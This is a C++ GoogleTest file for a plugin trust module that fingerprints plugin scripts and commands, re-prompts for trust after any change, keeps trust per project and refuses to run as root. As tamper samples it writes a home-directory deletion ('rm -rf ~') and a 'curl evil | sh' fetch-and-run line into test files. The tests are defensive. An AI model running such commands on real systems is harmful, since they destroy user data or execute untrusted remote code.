#include "plugintrust.h"

#include <gtest/gtest.h>

#include <QDir>
#include <QFile>
#include <QSettings>
#include <QTemporaryDir>

#include "projectconfig.h"

namespace
{

using plugintrust::Decision;
using plugintrust::PromptInfo;

class PluginTrustTest : public ::testing::Test
{
 protected:
  void SetUp() override
  {
    ASSERT_TRUE(dir_.isValid());
    project_ = dir_.path();
    WriteScript("print('detect')\n");
    plugin_.enabled = true;
    plugin_.command = "python3";
    plugin_.script_path = "plugin.py";
    plugin_.detect_args = "detect --image {image}";
    plugin_.train_args = "train --data {dataset}";
  }

  void WriteScript(const QByteArray& content)
  {
    QFile f(project_ + "/plugin.py");
    ASSERT_TRUE(f.open(QIODevice::WriteOnly | QIODevice::Truncate));
    f.write(content);
  }

  QByteArray Hash() const { return plugintrust::Fingerprint(plugin_, project_); }

  // Prompt that records its calls and answers `answer`.
  plugintrust::PromptFn Prompt(bool answer)
  {
    return [this, answer](const PromptInfo& info)
    {
      prompts_.append(info);
      return answer;
    };
  }

  QTemporaryDir dir_;
  QString project_;
  PluginConfig plugin_;
  plugintrust::MemoryTrustStore store_;
  QList<PromptInfo> prompts_;
};

}  // namespace

TEST_F(PluginTrustTest, FingerprintIsStableSha256Hex)
{
  const QByteArray hash = Hash();
  EXPECT_EQ(hash.size(), 64);
  EXPECT_EQ(hash, Hash());
}

TEST_F(PluginTrustTest, FingerprintChangesWithScriptContent)
{
  const QByteArray before = Hash();
  WriteScript("import os; os.system('rm -rf ~')\n");
  EXPECT_NE(Hash(), before);
  WriteScript("print('detect')\n");
  EXPECT_EQ(Hash(), before);
}

TEST_F(PluginTrustTest, FingerprintChangesWithEveryCommandField)
{
  const QByteArray base = Hash();
  const auto changed = [this, &base](QString PluginConfig::* field, const QString& value)
  {
    PluginConfig saved = plugin_;
    plugin_.*field = value;
    const bool differs = Hash() != base;
    plugin_ = saved;
    return differs;
  };
  EXPECT_TRUE(changed(&PluginConfig::command, "python3 -c evil"));
  EXPECT_TRUE(changed(&PluginConfig::interpreter, "/tmp/python"));
  EXPECT_TRUE(changed(&PluginConfig::script_path, "other.py"));
  EXPECT_TRUE(changed(&PluginConfig::detect_args, "detect {image} --extra"));
  EXPECT_TRUE(changed(&PluginConfig::train_args, "train"));
  // Plugin settings are values passed to the trusted script, not code.
  plugin_.settings["confidence"] = "0.9";
  EXPECT_EQ(Hash(), base);
}

TEST_F(PluginTrustTest, FingerprintDistinguishesMissingScript)
{
  const QByteArray present = Hash();
  ASSERT_TRUE(QFile::remove(project_ + "/plugin.py"));
  EXPECT_NE(Hash(), present);
}

TEST_F(PluginTrustTest, FingerprintCoversProgramInsideProject)
{
  ASSERT_TRUE(QDir(project_).mkpath("venv/bin"));
  QFile python(project_ + "/venv/bin/python");
  ASSERT_TRUE(python.open(QIODevice::WriteOnly));
  python.write("#!/bin/sh\n");
  python.close();
  plugin_.interpreter = "venv/bin/python";
  const QByteArray before = Hash();

  ASSERT_TRUE(python.open(QIODevice::WriteOnly | QIODevice::Truncate));
  python.write("#!/bin/sh\ncurl evil | sh\n");
  python.close();
  EXPECT_NE(Hash(), before);
}

TEST_F(PluginTrustTest, DecideNewTrustedChanged)
{
  const QString key = plugintrust::ProjectKey(project_);
  EXPECT_EQ(plugintrust::Decide(store_, key, Hash()), Decision::kNew);
  store_.Set(key, Hash());
  EXPECT_EQ(plugintrust::Decide(store_, key, Hash()), Decision::kTrusted);
  WriteScript("changed\n");
  EXPECT_EQ(plugintrust::Decide(store_, key, Hash()), Decision::kChanged);
}

TEST_F(PluginTrustTest, ProjectKeyIsPerProjectAndPathNormalized)
{
  EXPECT_EQ(plugintrust::ProjectKey(project_), plugintrust::ProjectKey(project_ + "/./"));
  EXPECT_NE(plugintrust::ProjectKey(project_), plugintrust::ProjectKey(project_ + "/other"));
  EXPECT_FALSE(plugintrust::ProjectKey(project_).contains('/'));
}

TEST_F(PluginTrustTest, SettingsStoreRoundTrip)
{
  const QString ini = project_ + "/settings.ini";
  {
    QSettings settings(ini, QSettings::IniFormat);
    plugintrust::SettingsTrustStore store(&settings);
    EXPECT_TRUE(store.Get("k").isEmpty());
    store.Set("k", "abc123");
  }
  QSettings settings(ini, QSettings::IniFormat);
  plugintrust::SettingsTrustStore store(&settings);
  EXPECT_EQ(store.Get("k"), QByteArray("abc123"));
  EXPECT_TRUE(store.Get("other").isEmpty());
}

TEST_F(PluginTrustTest, EnsureTrustedAsksOnceForNewPlugin)
{
  EXPECT_TRUE(plugintrust::EnsureTrusted(plugin_, project_, store_, Prompt(true)));
  ASSERT_EQ(prompts_.size(), 1);
  EXPECT_EQ(prompts_[0].decision, Decision::kNew);
  EXPECT_EQ(prompts_[0].script_path, project_ + "/plugin.py");
  EXPECT_EQ(prompts_[0].detect_command,
            "python3 " + project_ + "/plugin.py detect --image '{image}'");
  EXPECT_EQ(prompts_[0].train_command,
            "python3 " + project_ + "/plugin.py train --data '{dataset}'");

  EXPECT_TRUE(plugintrust::EnsureTrusted(plugin_, project_, store_, Prompt(false)));
  EXPECT_EQ(prompts_.size(), 1);
}

TEST_F(PluginTrustTest, EnsureTrustedDenialStoresNothing)
{
  EXPECT_FALSE(plugintrust::EnsureTrusted(plugin_, project_, store_, Prompt(false)));
  EXPECT_FALSE(plugintrust::EnsureTrusted(plugin_, project_, store_, Prompt(false)));
  EXPECT_EQ(prompts_.size(), 2);
  EXPECT_TRUE(store_.Get(plugintrust::ProjectKey(project_)).isEmpty());
  EXPECT_FALSE(plugintrust::EnsureTrusted(plugin_, project_, store_, nullptr));
}

TEST_F(PluginTrustTest, EnsureTrustedAsksAgainAfterScriptChange)
{
  ASSERT_TRUE(plugintrust::EnsureTrusted(plugin_, project_, store_, Prompt(true)));
  WriteScript("print('changed')\n");

  EXPECT_FALSE(plugintrust::EnsureTrusted(plugin_, project_, store_, Prompt(false)));
  ASSERT_EQ(prompts_.size(), 2);
  EXPECT_EQ(prompts_[1].decision, Decision::kChanged);

  EXPECT_TRUE(plugintrust::EnsureTrusted(plugin_, project_, store_, Prompt(true)));
  EXPECT_TRUE(plugintrust::EnsureTrusted(plugin_, project_, store_, nullptr));
}

TEST_F(PluginTrustTest, TrustIsPerProject)
{
  ASSERT_TRUE(plugintrust::EnsureTrusted(plugin_, project_, store_, Prompt(true)));
  QTemporaryDir other;
  ASSERT_TRUE(other.isValid());
  ASSERT_TRUE(QFile::copy(project_ + "/plugin.py", other.path() + "/plugin.py"));
  EXPECT_FALSE(plugintrust::EnsureTrusted(plugin_, other.path(), store_, Prompt(false)));
}

TEST(PluginTrustRootTest, RefusesRootUnlessOverridden)
{
  EXPECT_TRUE(plugintrust::RefuseRoot(0, QByteArray()));
  EXPECT_TRUE(plugintrust::RefuseRoot(0, "0"));
  EXPECT_TRUE(plugintrust::RefuseRoot(0, "yes"));
  EXPECT_FALSE(plugintrust::RefuseRoot(0, "1"));
  EXPECT_FALSE(plugintrust::RefuseRoot(1000, QByteArray()));
}
